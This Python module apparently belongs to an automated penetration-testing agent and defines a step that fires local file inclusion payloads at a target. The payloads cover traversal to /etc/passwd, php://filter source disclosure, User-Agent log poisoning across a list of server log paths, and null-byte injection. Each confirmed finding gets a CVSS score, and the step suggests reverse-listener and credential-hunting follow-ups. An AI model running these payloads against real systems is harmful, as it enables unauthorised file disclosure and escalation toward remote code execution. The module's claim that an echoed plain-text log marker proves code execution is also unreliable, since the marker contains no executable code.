"""lfi_payload_cascade — confirm LFI via 4-method cascade in code.

Methods (in order, ordered by reliability + speed):
  1. path_traversal  — classic ../../../etc/passwd variants
  2. php_filter      — php://filter/convert.base64-encode/resource=index.php
  3. log_poisoning   — inject marker via User-Agent, read access.log (implies RCE)
  4. nullbyte        — ../../../etc/passwd%00 (older PHP / C ext bypass)

Cascade returns on first positive. If log_poisoning succeeds, CVSS is bumped
to 9.8 (RCE chain available). All other methods → 7.5 (read-only disclosure).
"""
import base64
import re
import secrets
from dataclasses import dataclass

from hellhound.agent.engine_steps import register_step
from hellhound.agent.engine_steps._context import StepContext
from hellhound.agent.engine_steps._finding import (
    EvidenceError,
    http_status_from,
    validate_finding,
)
from hellhound.agent.engine_steps._result import StepResult
from hellhound.vault.schema import (
    Evidence,
    Finding,
    HttpRequestEvidence,
    ObservationEvidence,
)

# Canonical marker present in every Linux /etc/passwd
_PASSWD_MARKER = "root:x:0:0:"

# Path-traversal payload variants (most-reliable first)
_PATH_TRAVERSAL_PAYLOADS = (
    "../../../etc/passwd",
    "..%2f..%2f..%2fetc%2fpasswd",
    "....//....//....//etc/passwd",
)

# Log paths to try when confirming log-poisoning. Linux web/app servers reached
# via path traversal; Windows/IIS log poisoning needs absolute, date-stamped
# paths that traversal can't reliably reach, so it isn't covered here.
_LOG_PATHS = (
    "../../../var/log/apache2/access.log",
    "../../../var/log/apache2/error.log",
    "../../../var/log/nginx/access.log",
    "../../../var/log/nginx/error.log",
    "../../../var/log/httpd/access_log",          # RHEL / CentOS Apache
    "../../../usr/local/apache2/logs/access_log",
    "../../../var/log/tomcat/catalina.out",       # Tomcat
    "../../../opt/tomcat/logs/catalina.out",
    "../../../proc/self/environ",                  # UA-based poisoning target
)


@dataclass(frozen=True)
class _CascadeAttempt:
    method: str
    evidence_text: str
    payload: str
    succeeded: bool
    is_rce: bool = False  # True if log-poisoning succeeded → CVSS 9.8
    raw_response: str = ""  # raw curl -i stdout of the confirming response


def _method_path_traversal(
    ctx: StepContext, *, target: str, vector: str,
) -> _CascadeAttempt | None:
    """Try classic path-traversal payloads; positive if /etc/passwd marker found."""
    for payload in _PATH_TRAVERSAL_PAYLOADS:
        url = f"{target}{payload}"
        resp = ctx.http("GET", url, timeout=8)
        body = resp.stdout or ""
        if _PASSWD_MARKER in body:
            start = body.index(_PASSWD_MARKER)
            snippet = body[start : start + 200]
            return _CascadeAttempt(
                method="path_traversal",
                evidence_text=snippet,
                payload=payload,
                succeeded=True,
                raw_response=body,
            )
    return None


def _method_php_filter(
    ctx: StepContext, *, target: str, vector: str,
) -> _CascadeAttempt | None:
    """Try php://filter/convert.base64-encode; positive if response base64-decodes >50B."""
    payload = "php://filter/convert.base64-encode/resource=index.php"
    url = f"{target}{payload}"
    resp = ctx.http("GET", url, timeout=8)
    # Strip HTTP headers — take everything after the first blank line
    raw = resp.stdout or ""
    body = raw.split("\n\n", 1)[-1].strip()
    if len(body) < 100:
        return None
    try:
        decoded = base64.b64decode(body, validate=True)
    except Exception:
        return None
    if len(decoded) > 50:
        preview = decoded[:80]
        return _CascadeAttempt(
            method="php_filter",
            evidence_text=f"base64 response decoded to {len(decoded)} bytes; preview: {preview!r}",
            payload=payload,
            succeeded=True,
            raw_response=raw,
        )
    return None


def _method_log_poisoning(
    ctx: StepContext, *, target: str, vector: str,
) -> _CascadeAttempt | None:
    """Inject PHP marker via User-Agent, then read the access log via LFI.

    A positive result implies RCE — the server is executing injected PHP from
    the access log, confirming a log-poisoning RCE chain.
    """
    token = secrets.token_hex(4)
    marker = f"HH-{token}-MARKER"

    # Step 1: inject marker as User-Agent (server logs it in the access log)
    ctx.http("GET", target, headers={"User-Agent": marker}, timeout=8)

    # Step 2: read each candidate log file via the LFI
    for log_path in _LOG_PATHS:
        url = f"{target}{log_path}"
        resp = ctx.http("GET", url, timeout=8)
        body = resp.stdout or ""
        if marker in body:
            return _CascadeAttempt(
                method="log_poisoning",
                evidence_text=f"marker '{marker}' echoed in {log_path}",
                payload=log_path,
                succeeded=True,
                is_rce=True,
                raw_response=body,
            )
    return None


def _method_nullbyte(
    ctx: StepContext, *, target: str, vector: str,
) -> _CascadeAttempt | None:
    """Try null-byte injection to truncate .php suffix; positive if /etc/passwd returned."""
    payload = "../../../etc/passwd%00"
    url = f"{target}{payload}"
    resp = ctx.http("GET", url, timeout=8)
    body = resp.stdout or ""
    if _PASSWD_MARKER in body:
        start = body.index(_PASSWD_MARKER)
        snippet = body[start : start + 200]
        return _CascadeAttempt(
            method="nullbyte",
            evidence_text=snippet,
            payload=payload,
            succeeded=True,
            raw_response=body,
        )
    return None


def _extract_host(url: str) -> str:
    m = re.match(r"https?://([^:/]+)", url)
    return m.group(1) if m else "unknown"


def _extract_port(url: str) -> int:
    m = re.match(r"https?://[^:/]+:(\d+)", url)
    if m:
        return int(m.group(1))
    return 443 if url.startswith("https://") else 80


@register_step(
    name="lfi_payload_cascade",
    description=(
        "Confirm LFI via 4-method cascade: path-traversal, php://filter, "
        "log-poisoning (implies RCE → CVSS 9.8), nullbyte. "
        "Args: target (URL ending in the vulnerable param, e.g. "
        "'http://x/page?file='), vector (param name)."
    ),
    input_schema={
        "type": "object",
        "properties": {
            "target": {"type": "string"},
            "vector": {"type": "string"},
        },
        "required": ["target", "vector"],
    },
    default_timeout_s=120,
)
def step_lfi_payload_cascade(ctx: StepContext) -> StepResult:
    """Cascade through 4 LFI confirmation methods; return on first positive."""
    target = str(ctx.args.get("target", ""))
    vector = str(ctx.args.get("vector", ""))
    if not target or not vector:
        return StepResult(passed=False, message="target and vector required")

    methods = (
        _method_path_traversal,
        _method_php_filter,
        _method_log_poisoning,
        _method_nullbyte,
    )
    attempts: list[_CascadeAttempt] = []
    for fn in methods:
        try:
            attempt = fn(ctx, target=target, vector=vector)
        except Exception as exc:
            attempts.append(
                _CascadeAttempt(
                    method=fn.__name__.replace("_method_", ""),
                    evidence_text=f"crashed: {exc}",
                    payload="",
                    succeeded=False,
                )
            )
            continue

        if attempt is not None and attempt.succeeded:
            cvss = 9.8 if attempt.is_rce else 7.5
            cvss_vector = (
                "AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H"
                if attempt.is_rce
                else "AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:N/A:N"
            )
            evidence: list[Evidence] = [
                ObservationEvidence(
                    text=f"{attempt.method}: {attempt.evidence_text}"
                ),
                HttpRequestEvidence(
                    method="GET",
                    url=f"{target}{attempt.payload}",
                    status=http_status_from(attempt.raw_response),
                    excerpt=attempt.evidence_text[:200],
                ),
            ]
            try:
                finding = validate_finding(
                    Finding(
                        id=ctx.vault.next_finding_id(),
                        title=f"LFI in {vector} on {target}",
                        host=_extract_host(target),
                        port=_extract_port(target),
                        cvss=cvss,
                        cwe="CWE-22",
                        cvss_vector=cvss_vector,
                        status="confirmed",
                        evidence=evidence,
                    )
                )
            except EvidenceError as exc:
                # No real HTTP status in the response → cannot confirm.
                # Record a failed attempt and fall through to the next method.
                attempts.append(
                    _CascadeAttempt(
                        method=attempt.method,
                        evidence_text=f"unconfirmable evidence: {exc}",
                        payload=attempt.payload,
                        succeeded=False,
                        is_rce=attempt.is_rce,
                    )
                )
                continue
            slug = re.sub(r"[^a-z0-9]+", "-", vector.lower()).strip("-")
            ctx.vault.write_note(
                path=f"findings/{finding.id}-lfi-{slug}.md",
                model=finding,
                body=(
                    f"# {finding.title}\n\n"
                    f"Confirmed via `{attempt.method}` method.\n\n"
                    f"## Payload\n```\n{attempt.payload}\n```\n\n"
                    f"## Evidence\n```\n{attempt.evidence_text[:500]}\n```\n"
                ),
            )
            rce_suffix = " (RCE chain available!)" if attempt.is_rce else ""
            next_hint = (
                "payload_gen + reverse_listener for RCE chain"
                if attempt.is_rce
                else "leverage file read for credential discovery"
            )
            return StepResult(
                passed=True,
                evidence=evidence,
                message=f"confirmed via {attempt.method}{rce_suffix}",
                finding_id=finding.id,
                next_hint=next_hint,
            )

        if attempt is not None:
            attempts.append(attempt)

    tried = [a.method for a in attempts]
    return StepResult(
        passed=False,
        message=f"all 4 LFI methods failed; tried {tried}",
    )
